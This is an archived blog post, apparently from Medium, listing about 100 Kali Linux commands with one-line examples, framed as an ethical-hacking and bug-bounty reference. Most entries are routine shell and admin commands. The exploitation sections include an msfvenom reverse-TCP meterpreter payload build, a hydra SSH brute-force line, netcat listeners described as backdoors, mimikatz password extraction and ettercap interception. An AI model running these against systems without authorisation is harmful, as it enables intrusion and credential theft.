# 100 Kali Linux Commands for Penetration Testing

- **Source URL:** https://medium.com/@kanastain1/100-kali-linux-commands-for-penetration-testing-bf578c53b5b6?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250501124332/https://medium.com/@kanastain1/100-kali-linux-commands-for-penetration-testing-bf578c53b5b6
- **Fetched:** 2026-12-22
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/8969 (id 8969)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# 100 Kali Linux Commands for Penetration Testing

Hey everyone! Today, I want to share some essential Kali Linux commands that are frequently used in penetration testing. Whether you’re just staring out or already a pro, these commands will be incredibly useful for ethical hacking, bug bounty hunting, or simply exploring system security.

Kali Linux is a powerful operating system designed specifically for penetration testing and network security. To make the most of it, you need to master a variety of commands. In this article, I’ll break down these commands into several categories, staring from basic commands, file management, and moving on to specialized commands for penetration testing, such as vulnerability scanning, exploitation, and more.

Let’s dive in

# 1. Basic Commands

These are the foundational commands you’ll use daily.

1. **pwd**
**Example:** `pwd` → `/home/user`
2. **ls**
List files and directories.
**Example:** `ls -la` (shows all files, including hidden ones).
3. **cd**
Change directory.
**Example:** `cd /var/www`
4. **mkdir**
Create a new directory.
**Example:** `mkdir new_folder`
5. **rm**
Remove files or directories.
**Example:** `rm file.txt` or `rm -r folder` (to remove a directory).
6. **cp**
Copy files or directories.
**Example:** `cp file.txt /backup`
7. **mv**
Move or rename files.
**Example:** `mv file.txt new_name.txt`
8. **cat**
Display the contents of a file.
**Example:** `cat file.txt`
9. **echo**
Print text or write to a file.
**Example:** `echo "Hello World" > file.txt`
10. **man**
Display the manual for a command.
**Example:** `man ls`

# 2. File Management Commands

Commands for managing files and directories.

1. **chmod**
Change file permissions.
**Example:** `chmod 755 file.txt`
2. **chown**
Change file ownership.
**Example:** `chown user:group file.txt`
3. **find**
Search for files or directories.
**Example:** `find / -name "file.txt"`
4. **grep**
Search for text within files.
**Example:** `grep "password" file.txt`
5. **tar**
Create or extract archive files.
**Example:** `tar -cvf archive.tar folder/`
6. **zip**
 **/** **unzip**
Compress and extract zip files.
**Example:** `zip archive.zip file.txt`
7. **scp**
Copy files between local and remote systems.
**Example:** `scp file.txt user@remote:/path/`
8. **rsync**
Synchronize files between directories.
**Example:** `rsync -avz /source/ /destination/`
9. **du**
Show disk usage.
**Example:** `du -sh /folder/`
10. **df**
Display available disk space.
**Example:** `df -h`

# 3. Networking Commands

Commands for managing network connections.

1. **ifconfig**
Display network interface information.
**Example:** `ifconfig`
2. **ping**
Check connectivity to a host.
**Example:** `ping google.com`
3. **netstat**
Show network connections.
**Example:** `netstat -tuln`
4. **nmap**
Scan ports and networks.
**Example:** `nmap -sV 192.168.1.1`
5. **ssh**
Connect to a remote server.
**Example:** `ssh user@192.168.1.1`
6. **wget**
Download files from the web.
**Example:** `wget` [http://example.com/file.zip](http://example.com/file.zip)
7. **curl**
Transfer data to or from a server.
**Example:** `curl` [http://example.com](http://example.com)
8. **traceroute**
Trace the route packets take to a network host.
**Example:** `traceroute google.com`
9. **iptables**
Configure firewall rules.
**Example:** `iptables -L`
10. **tcpdump**
Capture network packets.
**Example:** `tcpdump -i eth0`

# 4. Penetration Testing Commands

Specialized commands for penetration testing.

1. **metasploit**
Exploitation framework.
**Example:** `msfconsole`
2. **sqlmap**
Automated SQL injection tool.
**Example:** `sqlmap -u` [http://example.com/page?id=1](http://example.com/page?id=1)
3. **nikto**
Web server vulnerability scanner.
**Example:** `nikto -h` [http://example.com](http://example.com)
4. **hydra**
Brute force attack tool.
**Example:** `hydra -l user -P passlist.txt ssh://192.168.1.1`
5. **john**
Password cracking tool.
**Example:** `john --wordlist=passwords.txt hash.txt`
6. **aircrack-ng**
Wireless network cracking tool.
**Example:** `aircrack-ng capture.cap`
7. **wpscan**
WordPress vulnerability scanner.
**Example:** `wpscan --url` [http://example.com](http://example.com)
8. **dirb**
Directory brute force tool.
**Example:** `dirb` [http://example.com](http://example.com)
9. **ncat**
Networking utility for reading/writing data across the network.
**Example:** `ncat -lvp 4444`
10. **ettercap**
Man-in-the-middle attack tool.
**Example:** `ettercap -T -i eth0`

# 5. Vulnerability Scanning Commands

Commands for scanning vulnerabilities.

1. **openvas**
Vulnerability scanning framework.
**Example:** `openvas-start`
2. **lynis**
Security auditing tool.
**Example:** `lynis audit system`
3. **nessus**
Vulnerability scanner.
**Example:** `nessus`
4. **gobuster**
Directory/file brute force tool.
**Example:** `gobuster dir -u http://example.com -w wordlist.txt`
5. **skipfish**
Web application security scanner.
**Example:** `skipfish -o output` [http://example.com](http://example.com)

# 6. Exploitation Commands

Commands for exploiting systems.

1. **msfvenom**
Create payloads for exploitation.
**Example:** `msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.1 LPORT=4444 -f exe > payload.exe`
2. **armitage**
GUI for Metasploit.
**Example:** `armitage`
3. **beef**
Browser exploitation framework.
**Example:** `beef-xss`
4. **setoolkit**
Social engineering toolkit.
**Example:** `setoolkit`
5. **exploitdb**
Exploit database.
**Example:** `searchsploit apache 2.4`

# 7. Post-Exploitation Commands

Commands for activities after exploitation.

1. **meterpreter**
Shell for post-exploitation.
**Example:** `meterpreter > shell`
2. **mimikatz**
Tool to extract passwords from memory.
**Example:** `mimikatz`
3. **powershell**
Run PowerShell scripts.
**Example:** `powershell -c "Get-Process"`
4. **netcat**
Create backdoors or transfer files.
**Example:** `nc -lvp 4444`
5. **wireshark**
Network packet analysis.
**Example:** `wireshark`

# 8. Miscellaneous Commands

Other useful commands.

1. **history**
Show command history.
**Example:** `history`
2. **crontab**
Schedule tasks.
**Example:** `crontab -e`
3. **alias**
Create command aliases.
**Example:** `alias ll='ls -la'`
4. **uname**
Display system information.
**Example:** `uname -a`
5. **whoami**
Show the current user.
**Example:** `whoami`

# 9. Monitoring Commands

Commands for system monitoring.

1. **top**
Display running processes.
**Example:** `top`
2. **htop**
Interactive version of`top`.
**Example:** `htop`
3. **ps**
Show processes.
**Example:** `ps aux`
4. **kill**
Terminate processes.
**Example:** `kill -9 PID`
5. **lsof**
List open files by processes.
**Example:** `lsof -i :80`

# 10. Security Commands

Commands for enhancing system security.

1. **fail2ban**
Prevent brute force attacks.
**Example:** `fail2ban-client status`
2. **ufw**
Simple firewall.
**Example:** `ufw enable`
3. **clamav**
Antivirus for Linux.
**Example:** `clamscan -r /home`
4. **chkrootkit**
Detect rootkits.
**Example:** `chkrootkit`
5. **rkhunter**
Detect rootkits and backdoors.
**Example:** `rkhunter --check`

# 11. Debugging Commands

Commands for debugging and troubleshooting.

1. **strace**
Trace system calls.
**Example:** `strace ls`
2. **ltrace**
Trace library calls.
**Example:** `ltrace ls`
3. **gdb**
Debug programs.
**Example:** `gdb ./program`
4. **valgrind**
Check for memory leaks.
**Example:** `valgrind ./program`
5. **dmesg**
Display kernel messages.
**Example:** `dmesg | grep error`

# 12. Virtualization Commands

Commands for managing virtual machines.

1. **virt-manager**
GUI for managing virtual machines.
**Example:** `virt-manager`
2. **virsh**
CLI for managing virtual machines.
**Example:** `virsh list`
3. **vagrant**
Tool for managing virtual environments.
**Example:** `vagrant up`
4. **docker**
Containerization tool.
**Example:** `docker ps`
5. **kubectl**
Manage Kubernetes clusters.
**Example:** `kubectl get pods`

# 13. Database Commands

Commands for managing databases.

1. **mysql**
CLI for MySQL.
**Example:** `mysql -u root -p`
2. **psql**
CLI for PostgreSQL.
**Example:** `psql -U user -d dbname`
3. **mongodb**
CLI for MongoDB.
**Example:** `mongo`
4. **sqlite3**
CLI for SQLite.
**Example:** `sqlite3 database.db`
5. **redis-cli**
CLI for Redis.
**Example:** `redis-cli`

# 14. Web Development Commands

Commands for web development.

1. **apachectl**
Manage Apache web server.
**Example:** `apachectl start`
2. **nginx**
Manage Nginx web server.
**Example:** `nginx -s reload`
3. **php**
Run PHP scripts.
**Example:** `php -f script.php`
4. **node**
Run Node.js scripts.
**Example:** `node app.js`
5. **npm**
Node.js package manager.
**Example:** `npm install express`

# 15. Automation Commands

Commands for automating tasks.

1. **ansible**
Automation tool for system configuration.
**Example:** `ansible-playbook playbook.yml`
2. **puppet**
Automation tool for infrastructure management.
**Example:** `puppet apply manifest.pp`
3. **chef**
Automation tool for system configuration.
**Example:** `chef-client`
4. **terraform**
Infrastructure as code tool.
**Example:** `terraform apply`
5. **jenkins**
Automation server for CI/CD.
**Example:** `jenkins`

# 16. Cloud Commands

Commands for managing cloud services.

1. **aws**
CLI for AWS.
**Example:** `aws s3 ls`
2. **gcloud**
CLI for Google Cloud.
**Example:** `gcloud compute instances list`
3. **az**
CLI for Azure.
**Example:** `az vm list`
4. **kops**
Manage Kubernetes clusters on AWS.
**Example:** `kops create cluster`
5. **helm**
Package manager for Kubernetes.
**Example:** `helm install my-app`

# Conclusion

That’s it! These are 100 essential Kali Linux commands for penetration testing and security-related tasks. I hope this guide helps you in your journey to becoming a skilled penetration tester or cybersecurity professional. Keep practicing and exploring!

If you have any questions or want to discuss further, feel free to leave a comment below. Happy hacking! 🚀

Regards

Kanasta’in

#KaliLinux #PenetrationTesting #EthicalHacking #CyberSecurity #BugBounty
